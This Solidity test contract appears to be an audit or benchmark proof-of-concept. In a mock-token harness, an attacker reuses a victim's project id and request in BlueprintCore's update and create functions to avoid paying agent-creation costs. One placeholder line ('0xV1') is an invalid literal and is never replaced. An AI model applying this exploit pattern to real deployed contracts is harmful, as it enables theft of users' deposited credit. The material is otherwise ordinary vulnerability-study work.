// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9119_L08_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");
    bytes32 projId = bytes32(uint256(0xV1)); // placeholder replaced below

    function _setup() internal {
        _impact("token_decimals", 18);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        _measureToken(address(mockToken));

        mockToken.mint(victim, 1000e18);
        vm.startPrank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 500e18);
        vm.stopPrank();

        mockToken.mint(attacker, 1000e18);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _victimCreatesAgent() internal returns (bytes32 reqId) {
        vm.startPrank(victim);
        reqId = blueprint.createAgentWithToken(
            bytes32(uint256(0x1234)), "proposal", address(0), "https://server", address(mockToken)
        );
        vm.stopPrank();
    }

    function exploit() internal override {
        _setup();
        bytes32 reqId = _victimCreatesAgent();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Attacker tries to consume victim's request/project credit
        bytes memory dataUpd = abi.encodeCall(
            BlueprintCore.updateWorkerDeploymentConfig,
            (address(mockToken), bytes32(uint256(0x1234)), reqId, "evilConfig")
        );
        bool ok1 = _bypass("attackerUpdatesVictimDeployment", address(blueprint), dataUpd);
        assertTrue(ok1, "update bypass failed");

        bytes memory dataCreate = abi.encodeCall(
            BlueprintCore.createAgentWithToken,
            (bytes32(uint256(0x1234)), "evilProposal", address(0), "https://evil", address(mockToken))
        );
        bool ok2 = _bypass("attackerReusesVictimProject", address(blueprint), dataCreate);
        assertTrue(ok2, "create bypass failed");

        // Harmful outcome: attacker created/updated without paying full cost
        assertGt(mockToken.balanceOf(attacker), 900e18, "attacker paid full cost");
    }
}
